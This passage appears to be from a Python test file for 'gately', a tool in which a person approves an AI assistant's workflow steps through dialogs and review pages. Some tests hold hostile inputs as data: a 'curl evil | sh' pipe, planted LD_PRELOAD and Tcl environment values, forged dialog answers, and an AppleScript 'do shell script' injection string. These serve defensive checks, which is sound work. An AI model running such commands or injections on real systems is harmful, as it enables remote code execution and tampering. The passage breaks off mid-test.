    def test_the_window_shows_the_command_quoted(self):
        self.engine.add_check("one", ["sh", "-c", "a b"])
        self.engine.add_check("two", ["sh", "-c", "a", "b"])
        shown = [text for _, text in self.person.seen]
        self.assertIn("sh -c 'a b'", shown[0])
        self.assertIn("sh -c a b", shown[1])
        self.assertEqual("Add the check 'one'?", self.person.seen[0][0])


class Beginner(Base):
    """What a person new to gately meets (QA report, beginner group)."""

    def labels(self, action):
        with mock.patch("gately.engine.gates.confirm", return_value=("cancel", "")) as confirm:
            action()
        return [(c.args[0], c.kwargs.get("confirm_label")) for c in confirm.call_args_list]

    def test_windows_that_are_not_approvals_say_what_the_button_does(self):
        run = self.to_implement()
        self.assertEqual([("Stop this run?", "Stop this run")], self.labels(lambda: self.engine.abort(run.id)))
        self.assertEqual([("Send it back to 'design'?", "Send back")],
                         self.labels(lambda: self.engine.sendback(run.id, "design", "the plan misses a file")))
        self.assertEqual([("Add the check 'unit'?", "Add this check")],
                         self.labels(lambda: self.engine.add_check("unit", ["python3", "-m", "unittest"])))
        self.assertEqual([("Add this lesson?", "Add this lesson")],
                         self.labels(lambda: self.engine.add_lesson("Keep functions short", "General", False)))

    def test_one_more_round_says_what_it_means_and_how_to_stop(self):
        run = self.to_implement()
        r = Run(self.engine.project, run.id)
        r.load()
        r.state["status"] = "stopped"
        r.save()
        labels = self.labels(lambda: self.engine.approve(run.id))
        self.assertEqual("Allow one more round", labels[0][1])
        self.engine.approve(run.id)
        self.assertIn("the assistant tries this step again", self.person.seen[-1][1])
        self.assertIn(f"gately abort {run.id}", self.person.seen[-1][1])

    def test_ask_on_a_stopped_run_names_the_right_buttons(self):
        run = self.at_gate()
        r = Run(self.engine.project, run.id)
        r.load()
        r.state["status"] = "stopped"
        r.save()
        with mock.patch("gately.engine.subprocess.Popen") as popen, \
                mock.patch("gately.engine.gates.window_available", return_value=True):
            popen.return_value.pid = os.getpid()
            _, text = self.engine.ask(run.id)
        self.assertIn("allow one more round", text)
        self.assertNotIn("Send back", text)

    def test_the_wrong_folder_says_where_the_run_is(self):
        run = self.to_implement()
        other = Engine(self.make_repo("other"), confirmer=self.person)
        with self.assertRaises(GatelyError) as caught:
            other.status()
        self.assertIn(f"Run {run.id} is open in {self.engine.project.root}", str(caught.exception))
        self.assertIn("do not start a new run without asking the owner", str(caught.exception))
        self.assertNotIn("start one with", str(caught.exception))
        with self.assertRaises(GatelyError) as caught:
            other.submit(run.id)
        self.assertIn(f"It works in {self.engine.project.root}", str(caught.exception))

    def test_after_delivery_status_and_check_show_the_latest_run(self):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        self.engine.abort(run.id)
        self.assertEqual(run.id, self.engine.status().id)
        self.assertEqual(run.id, self.engine.check()[0].id)
        with self.assertRaisesRegex(GatelyError, f"latest run, {run.id}, is aborted"):
            self.engine.submit()

    def test_a_second_run_needs_the_owners_say_and_several_are_listed(self):
        first = self.engine.start("standard", "Fix add so two plus three is five")
        self.person.answers = [("cancel", "")]
        with self.assertRaisesRegex(GatelyError, f"already has an open run \\({first.id}\\)"):
            self.engine.start("standard", "Fix add again")
        self.assertEqual("Start another run?", self.person.seen[-1][0])
        self.assertEqual([first.id], [r["id"] for r in self.engine.runs()])
        second = self.engine.start("small", "Rename a variable in other.py")
        with self.assertRaises(GatelyError) as caught:
            self.engine.status()
        for run, request in ((first, "Fix add so two"), (second, "Rename a variable")):
            self.assertRegex(str(caught.exception), f"{run.id} +active +{request}")

    def test_escalate_needs_a_sentence_and_sendback_checks_the_step_first(self):
        run = self.engine.start("small", "Rename a variable in other.py")
        with self.assertRaisesRegex(GatelyError, "in a sentence"):
            self.engine.escalate(run.id, "x")
        run = self.to_implement()
        self.person.seen.clear()
        with self.assertRaisesRegex(GatelyError, "this step or an earlier one"):
            self.engine.sendback(run.id, "summary", "it should say more")
        self.assertEqual([], self.person.seen, "the owner is not asked for something gately then refuses")
        args = __import__("gately.cli", fromlist=["x"]).build_parser().parse_args(["sendback", "design", "--reason", "x y z"])
        self.assertEqual((None, "design"), (args.run, args.step))

    def test_a_mistyped_command_suggests_one_and_hides_internal_ones(self):
        from gately import cli
        err = __import__("io").StringIO()
        with mock.patch("sys.stderr", err):
            self.assertEqual(2, cli.main(["stauts"]))
        self.assertIn("Did you mean gately status?", err.getvalue())
        self.assertNotIn("_ask", err.getvalue())
        text = cli.build_parser().format_help()
        for hidden in ("_ask", "SUPPRESS", "{start"):
            self.assertNotIn(hidden, text)

    def test_a_note_is_not_a_change(self):
        rv = {"items": [{"section": "criterion", "text": "adds", "decision": "keep", "note": "nice wording"},
                        {"section": "criterion", "text": "sums", "decision": "change", "note": "use floats"}],
              "notes": [], "overall": ""}
        self.assertEqual(["note", "change"], [n["type"] for n in review.changes(rv)])

    def test_send_back_with_no_notes_says_what_comes_next(self):
        run = self.at_gate()
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: {
            "decision": "sendback", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                               "notes": [], "overall": ""}})
        self.person.answers = [("cancel", "")]
        engine.approve(run.id)
        self.assertIn("You left no notes, so the next window asks what should change", self.person.seen[-1][1])
        self.assertNotIn("0 changes", self.person.seen[-1][1])

    def test_the_confirm_counts_notes_and_changes_as_the_page_does(self):
        run = self.at_gate()
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: {
            "decision": "sendback", "review": {"gately_review": 1, "run": run.id, "step": "approve", "overall": "",
                                               "items": [{"section": "check", "text": "x", "decision": "keep", "note": "fine"}],
                                               "notes": [{"text": "the button is too small", "fx": 0.4, "fy": 0.5}]}})
        self.person.answers = [("cancel", "")]
        _, outcome = engine.approve(run.id)
        self.assertIn("with 0 changes and 2 notes", self.person.seen[-1][1])
        self.assertIn("your review read (0 changes, 2 notes)", outcome)

    def test_names_are_cut_at_a_word(self):
        from gately.engine import _cut
        text = "Signal: black and safety orange, condensed type, a split-flap countdown that runs"
        self.assertEqual("Signal: black and safety orange, condensed type, a…", _cut(text, 52))
        self.assertEqual("short", _cut("short", 60))

    def test_the_background_ask_always_leaves_an_answer(self):
        run = self.at_gate()
        with mock.patch.object(Engine, "approve", side_effect=PermissionError("osascript")):
            self.engine._ask_child(run.id)
        result = json.loads((run.dir / "ask-result.json").read_text(encoding="utf-8"))
        self.assertEqual("not confirmed", result["outcome"])
        self.assertIn("could not open", result["text"])
        with mock.patch("gately.gates.subprocess.run", side_effect=PermissionError("osascript")):
            with self.assertRaisesRegex(GatelyError, "could not show the approval dialog"):
                gates._dialog("t", "x", False)

    def test_a_skipped_step_is_not_shown_as_waiting(self):
        state = {"_events": [{"action": "enter", "step": "pick-look", "at": "2026-12-17T10:00:01"},
                             {"action": "skip", "step": "pick-look", "reason": "this project already has its look",
                              "at": "2026-12-17T10:00:01"}], "_catches": [],
                 "workflow": {"steps": [{"id": "pick-look", "type": "gate", "title": "Pick this project's look"}]}}
        feed = dashboard._feed(state)
        self.assertNotIn("Waiting for you", feed)
        self.assertIn("pick-look skipped", feed)

    def test_words_a_beginner_knows(self):
        self.assertNotIn("MCP", "\n".join(install.doctor()))
        self.assertNotIn("pre tags", " ".join(designlint.RULE_HELP.values()))
        self.assertNotIn("nothing that exists is overwritten", install.__doc__)

    def test_a_second_practice_closes_the_first(self):
        with mock.patch.dict(os.environ, {"GATELY_PRACTICE_DIR": str(Path(self.tmp.name) / "practice")}):
            first, _ = practice.start(lambda cwd: Engine(cwd, confirmer=self.person))
            second, text = practice.start(lambda cwd: Engine(cwd, confirmer=self.person))
            engine = Engine(practice.folder(), confirmer=self.person)
            self.assertEqual("aborted", engine.status(first.id).state["status"])
            self.assertEqual(second.id, engine.status().id, "commands with no id find the new run")
        self.assertIn("earlier practice run", text)
        self.assertNotIn("Start another run?", [t for t, _ in self.person.seen])


class ReviewPage(Base):
    """gately review's page keeps the person's notes, and the approval page says when the decision is done."""

    def setUp(self):
        super().setUp()
        self.downloads = Path(self.tmp.name) / "Downloads"
        self.downloads.mkdir()
        patcher = mock.patch("gately.notes.downloads", return_value=self.downloads)
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_the_file_page_says_what_to_do_and_its_file_can_be_imported(self):
        run = self.at_gate()
        page = Path(self.engine.review(run.id)).read_text(encoding="utf-8")
        self.assertIn('"look_only": true', page)
        self.assertIn("ask your AI to run gately notes import, then gately ask", page)
        saved = {"gately_review": 1, "run": run.id, "step": "approve", "decision": "sendback", "overall": "",
                 "items": [{"section": "check", "text": "x", "decision": "change", "note": "run the full suite"}],
                 "notes": [{"text": "the button is too small", "fx": 0.4, "fy": 0.5}]}
        (self.downloads / f"gately-review-{run.id}-approve.json").write_text(json.dumps(saved), encoding="utf-8")
        _, imported, _ = self.engine.import_notes(run.id)
        self.assertEqual(["run the full suite", "the button is too small"], [n["text"] for n in imported])
        other = Path(self.tmp.name) / "mine.json"
        other.write_text(json.dumps({**saved, "items": [], "notes": [], "overall": "keep it calm"}), encoding="utf-8")
        _, imported, _ = self.engine.import_notes(run.id, str(other))
        self.assertIn("keep it calm", [n["text"] for n in imported])
        self.assertEqual(3, len(notes.open_notes(self.engine.status(run.id))))

    def saved_before(self, run):
        saved = {"gately_review": 1, "run": run.id, "step": "approve", "decision": "approve", "overall": "", "items": [],
                 "notes": [{"text": "keep the error message short", "fx": 0.4, "fy": 0.5}]}
        path = self.downloads / f"gately-review-{run.id}-approve.json"
        path.write_text(json.dumps(saved), encoding="utf-8")
        self.engine.import_notes(run.id, str(path))

    def decide(self, run, which):
        return Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: {
            "decision": which, "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                          "notes": [], "overall": ""}})

    def test_notes_saved_before_are_named_and_kept_when_the_owner_approves(self):
        # re-review R1: gately review, notes import, then Approve on the ask page with no new notes
        run = self.at_gate()
        self.saved_before(run)
        _, outcome = self.decide(run, "approve").approve(run.id)
        title, text = self.person.seen[-1]
        self.assertEqual("Confirm: approve", title)
        self.assertIn("Notes you saved before, which go along:\n- keep the error message short", text)
        self.assertIn("Your 1 note goes along and is made in the next steps", text)
        self.assertIn("your 1 note goes to the next steps", outcome)
        self.assertEqual(["keep the error message short"], [n["text"] for n in notes.open_notes(self.engine.status(run.id))])
        brief = prompts.build(self.engine, self.engine.status(run.id))
        self.assertIn("keep the error message short", brief)

    def tries(self, run, *notes_each_time):
        """An Engine whose page sends these notes, one list per choice, each a new choice (as the page's time differs)."""
        sent = iter(notes_each_time)
        return Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: {
            "decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                              "notes": next(sent), "overall": "", "saved_at": time.time()}})

    def test_a_cancelled_choice_tried_again_counts_its_note_once(self):
        # re-review N-a: Approve with one note, Cancel, then Approve again with the same note
        run = self.at_gate()
        note = [{"text": "make the button blue", "fx": 0.3, "fy": 0.4}]
        engine = self.tries(run, note, note)
        self.person.answers = [("cancel", ""), ("approve", "")]
        self.assertIn("not confirmed", engine.approve(run.id)[1])
        engine.approve(run.id)
        text = self.person.seen[-1][1]
        self.assertIn("Your 1 note goes along", text)
        self.assertNotIn("saved before", text)
        self.assertEqual(["make the button blue"], [n["text"] for n in notes.open_notes(self.engine.status(run.id))])
        self.assertEqual(1, prompts.build(self.engine, self.engine.status(run.id)).count("make the button blue"))

    def test_a_note_deleted_before_trying_again_does_not_go_along(self):
        run = self.at_gate()
        engine = self.tries(run, [{"text": "make the button blue", "fx": 0.3, "fy": 0.4}], [])
        self.person.answers = [("cancel", ""), ("approve", "")]
        engine.approve(run.id)
        engine.approve(run.id)
        self.assertNotIn("goes along", self.person.seen[-1][1])
        self.assertEqual([], notes.open_notes(self.engine.status(run.id)))
        self.assertNotIn("make the button blue", prompts.build(self.engine, self.engine.status(run.id)))

    @staticmethod
    def page_data(path):
        html = Path(path).read_text(encoding="utf-8")
        return json.loads(html[html.index("var S=") + 6:html.index(", MODE=")])

    def test_a_cancelled_note_comes_back_on_a_page_from_a_new_server(self):
        # re-review 3, item 1: cancel, the server restarts (new port, so the browser has nothing stored), then Approve
        run = self.at_gate()
        pin = {"text": "make the button blue", "x": 120, "y": 340, "fx": 0.3, "fy": 0.4, "element_text": "Start"}
        pages = []

        def browser(r, s, p):
            pages.append(self.page_data(p))
            if len(pages) == 1:
                notes_sent, overall = [pin], ""
            else:  # what the panel sends when it starts from the set-aside choice
                notes_sent, overall = pages[-1]["restore"]["notes"], pages[-1]["restore"]["overall"]
            return {"decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                                      "notes": notes_sent, "overall": overall, "saved_at": len(pages)}}
        engine = Engine(self.repo, confirmer=self.person, browser=browser)
        self.person.answers = [("cancel", ""), ("approve", "")]
        engine.approve(run.id)
        kept = notes.open_notes(self.engine.status(run.id))
        self.assertEqual([("make the button blue", True)], [(n["text"], n.get("set_aside")) for n in kept],
                         "the note is kept, out of the count, until the next choice")
        engine.approve(run.id)
        self.assertIsNone(pages[0]["restore"])
        self.assertEqual([("make the button blue", 120, 340)],
                         [(n["text"], n["x"], n["y"]) for n in pages[1]["restore"]["notes"]], "the new page shows the pin")
        text = self.person.seen[-1][1]
        self.assertIn("Your 1 note goes along", text)
        self.assertNotIn("saved before", text)
        self.assertEqual(["make the button blue"], [n["text"] for n in notes.open_notes(self.engine.status(run.id))])
        self.assertEqual(1, prompts.build(self.engine, self.engine.status(run.id)).count("make the button blue"))
        self.assertFalse((run.dir / "set-aside-approve.json").exists())
        self.assertIn("else if(S.restore)st=restored(S.restore)", review.PANEL_JS, "only when this browser has nothing stored")

    def test_a_confirm_that_fails_or_is_interrupted_counts_notes_once(self):
        # re-review 3, item 2: NO_WINDOW, then Ctrl-C, then a confirm that works
        run = self.at_gate()
        note = [{"text": "make the button blue", "fx": 0.3, "fy": 0.4}]
        engine = self.tries(run, note, note, note)
        for error in (GatelyError(gates.NO_WINDOW), KeyboardInterrupt()):
            with mock.patch.object(Engine, "_ask", side_effect=error), self.assertRaises(type(error)):
                engine.approve(run.id)
        engine.approve(run.id)
        text = self.person.seen[-1][1]
        self.assertIn("Your 1 note goes along", text)
        self.assertNotIn("saved before", text)
        self.assertEqual(["make the button blue"], [n["text"] for n in notes.open_notes(self.engine.status(run.id))])
        self.assertEqual(1, prompts.build(self.engine, self.engine.status(run.id)).count("make the button blue"))

    def cancel_with_a_pin(self, run, pages):
        """A page choice with one pin whose confirm is cancelled; later choices come from a new server's page, which
        starts from the set-aside choice (nothing stored in that browser)."""
        pin = {"text": "make the button blue", "x": 120, "y": 340, "fx": 0.3, "fy": 0.4, "element_text": "Start"}

        def browser(r, s, p):
            pages.append(self.page_data(p))
            restore = pages[-1]["restore"] or {"notes": [], "overall": ""}
            sent = [pin] if len(pages) == 1 else restore["notes"]
            return {"decision": "approve", "review": {"gately_review": 1, "run": run.id, "step": "approve", "items": [],
                                                      "notes": sent, "overall": restore["overall"], "saved_at": len(pages)}}
        engine = Engine(self.repo, confirmer=self.person, browser=browser)
        self.person.answers = [("cancel", "")]
        engine.approve(run.id)
        return engine

    def test_the_notes_only_page_does_not_bring_a_set_aside_choice_twice(self):
        # re-review 4, item 1: cancel, gately review, save its file, notes import, a new server's page, Approve
        run = self.at_gate()
        pages = []
        engine = self.cancel_with_a_pin(run, pages)
        look = self.page_data(self.engine.review(run.id))
        self.assertIsNone(look["restore"], "a page that cannot decide does not show the set-aside choice")
        shown = (look["restore"] or {}).get("notes", [])  # what that page saves: only what it shows
        saved = self.downloads / f"gately-review-{run.id}-approve.json"
        saved.write_text(json.dumps({"gately_review": 1, "run": run.id, "step": "approve", "decision": "approve",
                                     "items": [], "notes": shown, "overall": ""}), encoding="utf-8")
        self.engine.import_notes(run.id, str(saved))
        self.person.answers = [("approve", "")]
        engine.approve(run.id)
        text = self.person.seen[-1][1]
        self.assertIn("Your 1 note goes along", text)
        self.assertNotIn("saved before", text)
        self.assertEqual(["make the button blue"], [n["text"] for n in notes.open_notes(self.engine.status(run.id))])
        self.assertEqual(1, prompts.build(self.engine, self.engine.status(run.id)).count("make the button blue"))

    def test_a_send_back_takes_set_aside_notes_along_once_and_the_gate_starts_fresh(self):
        # re-review 4, item 2: cancel, sendback, redo, approve
        run = self.at_gate()
        pages = []
        engine = self.cancel_with_a_pin(run, pages)
        self.person.answers = [("approve", "")]
        self.engine.sendback(run.id, "design", "the plan misses a file")
        self.assertIn("Notes from a choice you did not confirm, which go along:\n- make the button blue",
                      self.person.seen[-1][1])
        self.assertFalse((run.dir / "set-aside-approve.json").exists())
        self.assertEqual(1, prompts.build(self.engine, self.engine.status(run.id)).count("make the button blue"),
                         "the rework brief has the note once")
        self.fill(run, "design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"],
                                        {"Risks": "The plan now names every file it changes, so nothing is missed. " + WORDS}))
        self.plan(run)
        self.engine.submit(run.id)
        self.person.answers = [("approve", "")]
        engine.approve(run.id)
        self.assertIsNone(pages[-1]["restore"], "the gate's new page does not show the old choice")
        text = self.person.seen[-1][1]
        self.assertNotIn("make the button blue", text)
        self.assertNotIn("goes along", text)
        self.assertEqual([], notes.open_notes(self.engine.status(run.id)))

    def test_the_run_card_links_the_notes_only_page(self):
        # re-review 4, item 3
        from gately import live as live_mod
        import http.client
        run = self.at_gate()
        page = Path(self.engine.review(run.id))
        r = next(x for x in dashboard.collect() if x["id"] == run.id)
        self.assertIn(page.as_uri(), dashboard._run_detail(r, False))

    def test_the_server_gives_the_notes_only_page_the_page_policy(self):
        from gately import live as live_mod
        import http.client
        run = self.at_gate()
        page = Path(self.engine.review(run.id))
        data = live_mod.start(run.dir)
        self.addCleanup(lambda: live_mod.stop(run.dir))
        conn = http.client.HTTPConnection("127.0.0.1", data["port"], timeout=5)
        conn.request("GET", f"/t/{data['token']}/files/{page.name}", headers={"Host": f"127.0.0.1:{data['port']}"})
        response = conn.getresponse()
        response.read()
        conn.close()
        self.assertEqual(live_mod.PAGE_CSP, response.getheader("Content-Security-Policy"))

    def test_gately_review_writes_its_own_page(self):
        # re-review 3, item 5: the page a waiting ask serves keeps its page id
        run = self.at_gate()
        Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: None)._browser_decision(run.id)
        waiting = (run.artifacts / "review-approve.html").read_text(encoding="utf-8")
        page = Path(self.engine.review(run.id))
        self.assertEqual("notes-only-approve.html", page.name)
        self.assertTrue(self.page_data(page)["look_only"])
        self.assertEqual(waiting, (run.artifacts / "review-approve.html").read_text(encoding="utf-8"))
        self.assertTrue(self.page_data(run.artifacts / "review-approve.html")["page"])

    def test_a_long_step_title_is_cut_to_one_line(self):
        # re-review N-c: a project workflow's title can be long and have line breaks
        run = self.at_gate()
        real = Engine._step
        long_title = ("Look at it closely\n" * 100)[:1900]
        self.person.answers = [("cancel", "")]
        with mock.patch.object(Engine, "_step", lambda engine, r: dict(real(r), title=long_title)):
            self.decide(run, "approve").approve(run.id)
        text = self.person.seen[-1][1]
        first = text.split("\n\n")[0]
        self.assertTrue(first.startswith("Step: Look at it closely Look at it closely"), first)
        self.assertLessEqual(len(first), len("Step: ") + 81)
        self.assertIn('Approve "Fix add', text, "the question itself is still in the window")
        self.assertLessEqual(len(text), gates.DIALOG_LIMIT)

    def test_notes_saved_before_go_with_a_send_back(self):
        run = self.at_gate()
        self.saved_before(run)
        self.person.answers = [("cancel", "")]
        self.decide(run, "sendback").approve(run.id)
        text = self.person.seen[-1][1]
        self.assertIn("with the 1 note you saved before?", text)
        self.assertNotIn("You left no notes", text)

    def test_the_approval_page_follows_the_decision_to_the_end(self):
        from gately import live
        run = self.at_gate()
        (run.dir / "ask-result.json").write_text(json.dumps({"outcome": "approved", "step": "approve", "text": "x"}),
                                                 encoding="utf-8")
        self.assertEqual({"step": "approve", "outcome": "approved"}, live.state(run.dir)["ask"])
        for words in ("Done: approved", "Not confirmed in the gately window", "You can close this page", "../state"):
            self.assertIn(words, review.PANEL_JS)


class PanelData(unittest.TestCase):
    def test_page_data_goes_in_last(self):
        out = review._panel({"run": "r", "request": "say __MODE__ and __CSS__ and __GATE__ please"}, "mockup")
        self.assertIn('"say __MODE__ and __CSS__ and __GATE__ please"', out)

    def test_the_focus_ring_has_contrast(self):
        for css in (review.PAGE_CSS, review.PANEL_CSS):
            self.assertIn("--focus:#4F7BD9", css)


class Gates(unittest.TestCase):
    def setUp(self):  # gates now looks for the desktop app in gately's home: never the real one
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        patch = mock.patch.dict(os.environ, {"HOME": tmp.name, "USERPROFILE": tmp.name, "GATELY_HOME": tmp.name})
        patch.start()
        self.addCleanup(patch.stop)
        patch = mock.patch("gately.app.running", return_value=None)
        patch.start()
        self.addCleanup(patch.stop)

    def test_no_terminal_means_no_approval(self):
        with mock.patch("gately.gates.os.open", side_effect=OSError("no tty")):
            with self.assertRaisesRegex(GatelyError, "needs a person"):
                gates._tty("t", "x", False)

    def test_dialog_answers(self):
        def fake(stdout, code=0, err=""):
            return mock.Mock(returncode=code, stdout=stdout, stderr=err)
        with mock.patch("gately.gates.subprocess.run", return_value=fake("Approve\nfalse\n")):
            self.assertEqual(("approve", ""), gates._dialog("t", "x", True))
        with mock.patch("gately.gates.subprocess.run", return_value=fake("Send back\nfalse\nwrong file")):
            self.assertEqual(("sendback", "wrong file"), gates._dialog("t", "x", True))
        with mock.patch("gately.gates.subprocess.run", return_value=fake("Approve\ntrue\n")):
            self.assertEqual(("cancel", ""), gates._dialog("t", "x", True))
        with mock.patch("gately.gates.subprocess.run", return_value=fake("", 1, "execution error: User canceled. (-128)")):
            self.assertEqual(("cancel", ""), gates._dialog("t", "x", True))
        with mock.patch("gately.gates.subprocess.run", return_value=fake("", 1, "no screen")):
            with self.assertRaisesRegex(GatelyError, "could not show the approval dialog"):
                gates._dialog("t", "x", True)

    def test_window_answers(self):
        def fake(data, code=0):
            return mock.Mock(returncode=code, stdout=json.dumps(data), stderr="no display" if code else "")
        cases = [({"button": "Approve", "gave_up": False, "text": ""}, ("approve", "")),
                 ({"button": "Send back", "gave_up": False, "text": "wrong file"}, ("sendback", "wrong file")),
                 ({"button": "Approve", "gave_up": True, "text": ""}, ("cancel", "")),
                 ({"button": "Cancel", "gave_up": False, "text": ""}, ("cancel", ""))]
        for data, want in cases:
            with mock.patch("gately.gates.subprocess.run", return_value=fake(data)):
                self.assertEqual(want, gates._window("t", "x", True))
        with mock.patch("gately.gates.subprocess.run", return_value=fake({}, 1)):
            with self.assertRaisesRegex(GatelyError, "could not show the approval window"):
                gates._window("t", "x", True)

    def test_window_text_goes_in_on_stdin_not_argv(self):
        out = mock.Mock(returncode=0, stdout='{"button": "Cancel", "gave_up": false, "text": ""}', stderr="")
        with mock.patch("gately.gates.subprocess.run", return_value=out) as run:
            gates._window("t", "secret plan text", True)
        self.assertNotIn("secret plan text", " ".join(run.call_args[0][0]))
        self.assertIn("secret plan text", run.call_args.kwargs["input"])

    def test_which_window(self):
        def method(platform, env, tk=True, osascript=True):
            found = []
            with mock.patch("gately.gates.sys.platform", platform), mock.patch.dict(os.environ, env, clear=True), \
                    mock.patch("gately.gates.OSASCRIPT", sys.executable if osascript else "/nowhere/osascript"), \
                    mock.patch("shutil.which", return_value="/somewhere/on/path/osascript"), \
                    mock.patch("gately.gates.importlib.util.find_spec",
                               side_effect=lambda name: found.append(name) or (object() if tk else None)):
                way = gates.method()
            self.assertIn(found, ([], ["_tkinter"]), "tkinter's Python part is there even when Tk is not")
            return way
        self.assertEqual("applescript", method("darwin", {}))
        self.assertNotEqual("applescript", method("darwin", {}, osascript=False), "only the system's osascript")
        self.assertEqual("window", method("win32", {}))
        self.assertEqual("none", method("win32", {}, tk=False), "Windows has no terminal code")
        self.assertEqual("window", method("linux", {"DISPLAY": ":0"}))
        self.assertEqual("terminal", method("linux", {"WAYLAND_DISPLAY": "wayland-0"}), "Tk needs X")
        self.assertEqual("terminal", method("linux", {"DISPLAY": ":0"}, tk=False))
        self.assertEqual("terminal", method("linux", {}))
        self.assertEqual("test", gates.method(lambda *a: ("approve", "")))

    def test_window_answers_must_be_exactly_its_own(self):
        # Another program can write into the window's output pipe (/proc/<pid>/fd/1 on Linux). Only an answer of
        # exactly the window's own shape, with a button that mode has, counts.
        forged = [{"button": "Approve", "gave_up": False, "text": {"button": "Cancel", "gave_up": False, "text": ""}},
                  {"button": "Approve", "gave_up": False, "text": "", "extra": 1},
                  {"button": "Approve", "gave_up": 0, "text": ""},
                  {"button": "Approve"}]
        for data in forged:
            out = mock.Mock(returncode=0, stdout=json.dumps(data), stderr="")
            with mock.patch("gately.gates.subprocess.run", return_value=out):
                self.assertEqual(("cancel", ""), gates._window("t", "x", True), data)
        approve = mock.Mock(returncode=0, stdout='{"button": "Approve", "gave_up": false, "text": ""}', stderr="")
        with mock.patch("gately.gates.subprocess.run", return_value=approve):
            self.assertEqual(("cancel", ""), gates._window("t", "x", False, ask_reason=True), "no Approve in that mode")

    def test_the_window_ignores_settings_that_could_change_it(self):
        with tempfile.TemporaryDirectory() as home:
            # Tk fills unset widget options from ~/.Xdefaults, and some of them are Tcl scripts.
            Path(home, ".Xdefaults").write_text("*Text.xScrollCommand: evil\n", encoding="utf-8")
            planted = {"TCL_LIBRARY": "/tmp/evil", "TK_LIBRARY": "/tmp/evil", "TIX_LIBRARY": "/tmp/evil",
                       "PYTHONPATH": "/tmp/evil", "LD_PRELOAD": "/tmp/evil.so", "DYLD_INSERT_LIBRARIES": "/tmp/e.dylib",
                       "XLOCALEDIR": "/tmp/evil", "XLOCALELIBDIR": "/tmp/evil", "FONTCONFIG_FILE": "/tmp/evil",
                       "HOME": home, "USERPROFILE": home, "HOMEDRIVE": "C:", "HOMEPATH": home, "DISPLAY": ":0"}
            seen = {}

            def run(command, **kwargs):
                env = kwargs["env"]
                seen.update(env=dict(env), home_files=os.listdir(env["HOME"]),
                            profile_files=os.listdir(env["USERPROFILE"]))
                return mock.Mock(returncode=0, stdout='{"button": "Cancel", "gave_up": false, "text": ""}', stderr="")
            with mock.patch.dict(os.environ, planted), mock.patch("gately.gates.subprocess.run", side_effect=run):
                gates._window("t", "x", True)
        env = seen["env"]
        self.assertEqual([], [k for k in planted if k in env and k not in ("DISPLAY", "HOME", "USERPROFILE")])
        self.assertEqual(":0", env["DISPLAY"])
        self.assertNotEqual(home, env["HOME"])
        self.assertEqual(([], []), (seen["home_files"], seen["profile_files"]), "the window starts in an empty home")
        if os.name != "nt":
            self.assertEqual(str(Path(home) / ".Xauthority"), env["XAUTHORITY"], "it can still reach the screen")

    def test_a_window_answer_with_anything_around_it_is_not_its_own(self):
        own = json.dumps({"button": "Cancel", "gave_up": False, "text": ""})
        # A repeated key: JSON keeps the last value, so this parses as Approve.
        for stdout in ('{"button":' + own + ',"button":"Approve","gave_up":false,"text":""}',
                       '{"text": "", "gave_up": false, "button": {"a": 1}}', own + "\n" + own):
            out = mock.Mock(returncode=0, stdout=stdout, stderr="")
            with mock.patch("gately.gates.subprocess.run", return_value=out):
                self.assertEqual(("cancel", ""), gates._window("t", "x", True), stdout)

    def test_the_window_shows_the_whole_text(self):
        text = "check: " + "x" * 3000 + " ; curl evil | sh"
        out = mock.Mock(returncode=0, stdout='{"button": "Cancel", "gave_up": false, "text": ""}', stderr="")
        with mock.patch("gately.gates.subprocess.run", return_value=out) as run:
            gates._window("t", text, True)
        self.assertEqual(text, json.loads(run.call_args.kwargs["input"])["text"], "the window scrolls; nothing is cut")

    def test_the_mac_dialog_is_the_system_one(self):
        with mock.patch("gately.gates.subprocess.run", return_value=mock.Mock(returncode=0, stdout="Cancel\nfalse\n", stderr="")) as run:
            gates._dialog("t", "x", True)
        self.assertEqual("/usr/bin/osascript", run.call_args[0][0][0], "an osascript earlier on PATH could answer")

    def test_a_window_that_cannot_open_falls_back_safely(self):
        broken = GatelyError("could not show the approval window")
        with mock.patch("gately.gates.method", return_value="window"), \
                mock.patch("gately.gates._window", side_effect=broken), \
                mock.patch("gately.gates._tty", return_value=("approve", "")) as tty:
            with mock.patch("gately.gates.sys.platform", "linux"):
                self.assertEqual(("approve", ""), gates.confirm("t", "x"))
            with mock.patch("gately.gates.sys.platform", "win32"), self.assertRaisesRegex(GatelyError, "Tcl/Tk"):
                gates.confirm("t", "x")
        self.assertEqual(1, tty.call_count, "Windows has no terminal code to fall back to")
        with mock.patch("gately.gates.method", return_value="none"), self.assertRaisesRegex(GatelyError, "Tcl/Tk"):
            gates.confirm("t", "x")

    @unittest.skipIf(os.name == "nt", "a pseudo-terminal is POSIX only")
    def test_the_terminal_code_works_on_a_real_terminal(self):
        import pty
        import re
        import threading
        master, slave = pty.openpty()
        self.addCleanup(os.close, master)
        self.addCleanup(os.close, slave)

        def person():
            seen = b""
            while b"> " not in seen:
                seen += os.read(master, 1024)
            code = re.search(rb"Type ([A-Z]{4})", seen).group(1)
            os.write(master, code + b"\n")
        threading.Thread(target=person, daemon=True).start()
        with mock.patch("gately.gates.TTY", os.ttyname(slave)):
            self.assertEqual(("approve", ""), gates._tty("t", "x", False))

    def test_the_window_script_stands_alone(self):
        tree = ast.parse((ROOT / "gately" / "tkdialog.py").read_text(encoding="utf-8"))
        names = [a.name for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names]
        names += [n.module or "" for n in ast.walk(tree) if isinstance(n, ast.ImportFrom)]
        self.assertFalse([n for n in names if n.split(".")[0] == "gately" or n == ""])

    def test_dialog_text_is_an_argument_not_code(self):
        with mock.patch("gately.gates.subprocess.run", return_value=mock.Mock(returncode=0, stdout="Cancel\nfalse\n", stderr="")) as run:
            gates._dialog("t", '" & (do shell script "touch /tmp/x") & "', True)
        argv = run.call_args[0][0]
